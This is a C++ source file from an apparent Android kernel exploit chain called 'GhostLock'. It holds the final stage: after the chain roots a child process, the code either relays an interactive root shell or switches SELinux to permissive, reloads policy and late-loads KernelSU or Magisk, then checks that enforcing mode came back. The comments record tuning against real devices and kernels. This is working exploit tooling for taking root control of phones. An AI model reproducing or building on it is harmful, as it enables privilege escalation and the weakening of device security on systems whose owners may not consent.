/*
 * GhostLock — root_child frontend procedure (Batch 4, D1=B).
 *
 * The handoff step moved out of ExploitProcedure; the body is unchanged except
 * for using the ExploitSession parameter instead of the procedure's member.
 */

#include "session/root_child_frontend.hpp"

#include "attack/ops.hpp"
#include "route/route_api.hpp"
#include "session/exploit_session.hpp"
#include "session/handoff_probe.hpp"
#include "session/victim_process.hpp"

#include <unistd.h>

#include <cerrno>
#include <cstdint>

namespace ghostlock::session::frontend {
    StageResult RootChildPolicy::run(ExploitSession &session, const VictimChain &chain) {
        return run_root_child_handoff(session, chain);
    }

    /* Stage: settle, root-shell handoff and KernelSU late-load. */
    StageResult run_root_child_handoff(ExploitSession &session, const VictimChain &chain) {
        const int32_t child_alive = chain.child_alive;
        const int32_t ever_rooted = chain.ever_rooted;
        /* SESSION-02: the victim protocol pipes and parked handoff state are owned
         * by the session; the child pid is owned by the victim context. */
        victim::VictimContext &pipes = session.victim;
        const pid_t child = pipes.child();
        pid_t &parked_child = session.parked_victim;
        support::UniqueFd &parked_cmd_w = session.parked_victim_cmd;

        /* Let the repaired credential and reclaimed waiter state settle before the
         * rooted child reloads SELinux policy and late-loads KernelSU.  Dispatching
         * immediately regressed the proven 5.15 path: KernelSU loaded, then init
         * exited during policy recovery and the device panicked. */
        usleep(session::g_exploit_session.profile.handoff_pre_dispatch_settle_ms() * 1000U);
        attack::timer_mark("exploit complete");
        /* Paired with the "start" sample in the backend: the delta between them
         * is what shows a device that throttled or ran short of memory while the
         * chain ran, which no single sample can distinguish from one that was
         * already slow. */
        support::log_environment("end");
        if (!ever_rooted) {
            pr_error("w2 never rooted a child\n");
            return StageResult::Failed;
        }
        /* Root-shell debug arm: a live victim has a fresh pty pair; a parked
         * child was spawned without one (its slave is closed when parked). */
        const bool root_shell = pipes.pty_master.valid();
        if (root_shell && !child_alive) {
            pr_error("root shell: final child is parked (no tty); reboot and retry\n");
            return StageResult::Failed;
        }
        if (child_alive) {
            errno = 0;
            const ssize_t sent = write(pipes.cmd_write.get(), "G", 1);
            pr_info("handoff: child=%d alive=%d sent=%zd errno=%d\n", child,
                    child_alive, sent, errno);
            if (sent != 1)
                pr_warning("failed to start root shell (child exited early)\n");
            pipes.cmd_write.reset();
            waitpid(child, nullptr, WNOHANG);
            (void) pipes.release_child();
            parked_cmd_w.reset();
        } else if (parked_child > 0) {
            if (write(parked_cmd_w.get(), "G", 1) != 1)
                pr_warning("failed to start root shell (parked child exited)\n");
            parked_cmd_w.reset();
            waitpid(parked_child, nullptr, WNOHANG);
        } else {
            pr_warning("skipping late-load: child died during W3\n");
        }
        pipes.uid_read.reset();

        if (root_shell) {
            const int32_t relay_rc = victim::run_root_shell_relay(pipes);
            pipes.pty_master.reset();
            attack::timer_mark("root shell complete");
            if (relay_rc != 0) {
                pr_error("root shell: relay failed\n");
                return StageResult::Failed;
            }
            pr_success("root shell ended\n");
            return StageResult::Done;
        }

        HandoffPollPolicy handoff_policy;
        handoff_policy.module_poll_attempts =
                session::g_exploit_session.profile.handoff_module_poll_attempts();
        handoff_policy.module_poll_interval_ms =
                session::g_exploit_session.profile.handoff_module_poll_interval_ms();
        handoff_policy.enforce_poll_attempts =
                session::g_exploit_session.profile.handoff_enforce_poll_attempts();
        handoff_policy.enforce_poll_interval_ms =
                session::g_exploit_session.profile.handoff_enforce_poll_interval_ms();
        const HandoffProbeResult handoff_result =
                handoff_probe_run(handoff_policy, session.handoff_report_rfd.get(),
                                  session.handoff_report_token);
        /* Fail closed on the handoff (2026-11-29): a manager is "ready" only
         * when SELinux was actually restored. The 2026-11-28 run looked ready
         * from a pre-fixup "[+] KernelSU already loaded" line while the root
         * script had died inside the policy fixup, leaving the device
         * permissive; a permissive device is not a usable result, so the stage
         * fails and the app turns it into the reboot prompt. */
        pr_info("handoff probe: token=%d module_live=%d log_loaded=%d summary_ok=%d summary_fail=%d enforce_restored=%d enforce_ok=%d rfd=%d\n",
                handoff_result.token_seen ? 1 : 0, handoff_result.module_visible ? 1 : 0,
                handoff_result.ksu_log_loaded ? 1 : 0, handoff_result.handoff_ok ? 1 : 0,
                handoff_result.handoff_failed ? 1 : 0, handoff_result.enforce_restored ? 1 : 0,
                handoff_result.enforce_ok ? 1 : 0, session.handoff_report_rfd.get());
        const int32_t kernelsu_ready =
                (handoff_result.ready() && handoff_result.enforce_ok) ? 1 : 0;
        if (handoff_result.enforce_ok)
            pr_info("enforce=1 (enforcing)\n");
        else
            pr_warning("enforce=0 (still permissive)\n");

        /* Fixup: permissive, load_policy, late-load. Module init re-enforces;
         * policy reload keeps it working after enforcing is back. The summary
         * line makes the verdict manager-agnostic: a Magisk handoff has no
         * kernelsu module line to find, so its "handoff=ok" is readiness. */
        if (kernelsu_ready) {
            if (handoff_result.ksu_log_loaded || handoff_result.module_visible)
                pr_success("KernelSU ready\n");
            else
                pr_success("root manager ready\n");
        } else {
            if (handoff_result.handoff_failed)
                pr_error("handoff: the root manager did not become ready\n");
            else if (handoff_result.ksu_log_failed)
                pr_error("handoff: KernelSU module load failed\n");
            else if (!handoff_result.ready())
                pr_error("handoff: no root manager became ready\n");
            else
                pr_error("SELinux not restored (fixup or handoff incomplete); reboot before retrying\n");
            attack::timer_mark("handoff incomplete");
            return StageResult::Failed;
        }
        attack::timer_mark("handoff complete");
        return StageResult::Done;
    }
} // namespace ghostlock::session::frontend
